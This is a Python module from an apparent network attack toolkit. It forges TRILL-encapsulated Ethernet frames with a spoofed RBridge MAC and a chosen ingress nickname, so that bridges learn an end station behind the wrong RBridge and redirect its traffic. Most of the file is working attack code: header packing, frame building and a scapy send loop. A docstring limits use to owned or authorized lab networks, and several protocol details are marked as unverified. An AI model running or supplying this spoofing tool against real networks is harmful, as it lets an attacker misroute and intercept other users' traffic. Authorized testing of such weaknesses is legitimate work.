"""TRILL control abuse: forge TRILL-encapsulated data frames with chosen RBridge nicknames.

TRILL (Transparent Interconnection of Lots of Links, RFC 6325) connects bridges that route at layer 2. A frame
entering the campus is encapsulated: an outer Ethernet header addressed to the next-hop RBridge, a TRILL header
with the egress and ingress RBridge nicknames and a hop count, then the original Ethernet frame. Each RBridge
learns which end-station MAC addresses sit behind which ingress nickname from the frames it receives, and
forwards by the egress nickname. The TRILL header is not authenticated in the base protocol.

This module sends TRILL-encapsulated data frames from the operator's port. The outer source is the RBridge MAC the
operator claims, and the ingress nickname is the one the operator chooses. A receiver that learns the inner
source MAC behind that ingress nickname maps the end station to the wrong RBridge, and frames for that station
are sent to the claimed RBridge instead of the real one. The module does not read replies, does not run IS-IS,
and does not know the campus; the effect is seen in the receivers' forwarding tables.

SPB (IEEE 802.1aq) is NOT covered here: this module sends TRILL data frames only. SPB control messages (IS-IS
LSPs) are not implemented.

Frame layout: outer Ethernet II (destination = next-hop RBridge MAC, source = claimed RBridge MAC, EtherType 0x22F3),
then the 6-octet TRILL header: version (2 bits), reserved (2), multi-destination M (1), options length (5), hop count
(6), egress nickname (2), ingress nickname (2), then the inner Ethernet frame.

Verified from sources: the TRILL header fields V, R, M, Op-Length and Hop Count in a 16-bit word, followed by the
egress and ingress RBridge nicknames of 16 bits each; the nickname values 0x0000 (no nickname), 0x0001 to 0xFFBF
(dynamically allocated) and 0xFFC0 (any RBridge); the multicast addresses 01-80-C2-00-00-40 (All-RBridges) and
01-80-C2-00-00-41 (All-IS-IS-RBridges); the outer header being rebuilt at each hop.

NOT verified against the sources used: the TRILL EtherType 0x22F3 (the module uses it), the bit positions inside
the first 16-bit word (the module packs V, R, M, Op-Length and Hop Count in that order from the top bit), and
whether a receiver accepts an ingress nickname that is not its own neighbour's. The module marks them.

Intended only for networks you own or are explicitly authorized to test. Misdirected frames can leave a campus
and reach hosts you do not control. Run it only on a lab campus.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_TRILL = 0x22F3           # NOT verified in the sources retrieved
NICKNAME_MIN = 0x0001
NICKNAME_MAX = 0xFFBF              # dynamically allocated range; 0xFFC0 and up are reserved
TRILL_VERSION = 0
MAX_HOP_COUNT = 63
MAX_PAYLOAD = 1400
MAX_COUNT = 20
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class TrillConfig:
    iface: str                          # operator interface, on the TRILL campus under test
    source_mac: str = ""                # outer source = the RBridge MAC claimed; empty = this interface's MAC
    next_hop: str = "01:80:c2:00:00:40"  # outer destination: next-hop RBridge MAC, or All-RBridges multicast
    egress_nickname: int = 0x0003       # 1 to 0xFFBF
    ingress_nickname: int = 0x0002      # the nickname claimed as the ingress RBridge, 1 to 0xFFBF
    hop_count: int = 20                 # 0 to 63
    multi_destination: bool = False     # M bit; set for multi-destination frames
    inner_source: str = "02:00:00:00:00:e1"  # the end station MAC the receivers are asked to learn
    inner_destination: str = "ff:ff:ff:ff:ff:ff"
    inner_ethertype: int = 0x0800       # 0x0600 to 0xFFFF
    payload: bytes = b"\x00\x01\x02\x03"  # 1 to 1400 octets
    count: int = 3                      # frames to send, 1 to 20
    interval: float = 0.5               # seconds between frames
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if len(bytes.fromhex(self.next_hop.replace(":", ""))) != 6:
            raise ValueError("The next hop must be a 6-octet MAC address.")
        for label, value in (("egress nickname", self.egress_nickname), ("ingress nickname", self.ingress_nickname)):
            if not NICKNAME_MIN <= value <= NICKNAME_MAX:
                raise ValueError(f"The {label} must be between 0x0001 and 0xFFBF.")
        if not 0 <= self.hop_count <= MAX_HOP_COUNT:
            raise ValueError("The hop count must be between 0 and 63.")
        normalize_unicast_mac(self.inner_source)
        if len(bytes.fromhex(self.inner_destination.replace(":", ""))) != 6:
            raise ValueError("The inner destination must be a 6-octet MAC address.")
        if not 0x0600 <= self.inner_ethertype <= 0xFFFF:
            raise ValueError("The inner EtherType must be 0x0600 to 0xFFFF.")
        if not 1 <= len(self.payload) <= MAX_PAYLOAD:
            raise ValueError(f"The payload must be between 1 and {MAX_PAYLOAD} octets.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class TrillStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_trill_header(hop_count: int, multi_destination: bool, egress: int, ingress: int) -> bytes:
    """Six octets: version, reserved, M, options length (0), hop count in one 16-bit word, then nicknames."""
    word = (TRILL_VERSION << 14) | (0 << 12) | (int(multi_destination) << 11) | (0 << 6) | (hop_count & 0x3F)
    return struct.pack(">HHH", word, egress, ingress)


def build_trill_frame(config: TrillConfig, source_mac: str) -> Packet:
    """Outer Ethernet II frame with EtherType 0x22F3, the TRILL header and the inner Ethernet frame."""
    inner = Ether(src=normalize_unicast_mac(config.inner_source), dst=config.inner_destination,
                  type=config.inner_ethertype) / Raw(load=config.payload)
    header = build_trill_header(config.hop_count, config.multi_destination, config.egress_nickname,
                                config.ingress_nickname)
    return Ether(src=normalize_unicast_mac(source_mac), dst=config.next_hop, type=ETHERTYPE_TRILL) / Raw(
        load=header + bytes(inner)
    )


def run_trill_abuse(
    config: TrillConfig,
    stop_event: threading.Event,
    on_progress: Callable[[TrillStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> TrillStats:
    """Send `count` forged TRILL data frames, one per interval, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = (
        f"{config.count} TRILL frame(s) from RBridge {mac} claiming ingress nickname 0x{config.ingress_nickname:04x}, "
        f"egress 0x{config.egress_nickname:04x}, inner source {config.inner_source}"
    )

    if config.dry_run:
        stats = TrillStats(source_mac=mac, status=f"Dry run: would send {summary}. Nothing sent.")
        on_progress(replace(stats))
        return stats

    stats = TrillStats(source_mac=mac)
    for _ in range(config.count):
        if stop_event.is_set():
            break
        send(build_trill_frame(config, mac), iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} of {config.count} requested TRILL frame(s) ({summary}). Check the RBridges' forwarding "
        "tables for the inner source MAC; this module does not read the replies or run IS-IS."
    )
    on_progress(replace(stats))
    return stats
